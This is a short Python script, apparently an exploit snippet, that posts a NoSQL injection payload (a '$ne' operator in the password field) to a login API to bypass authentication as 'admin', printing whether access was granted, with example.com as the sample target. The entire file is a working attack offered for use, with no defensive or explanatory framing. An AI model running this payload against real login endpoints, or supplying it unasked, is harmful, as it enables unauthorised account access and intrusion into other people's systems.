import requests
def exploit_nosql_injection(url):
    payload = {"username": "admin", "password": {"$ne": "wrong_password"}}
    response = requests.post(url, json=payload)
    if response.status_code == 200:
        print("NoSQL Injection successful! Access granted.")
    else:
        print("Injection failed.")
# Example usage
exploit_nosql_injection("http://example.com/api/login")
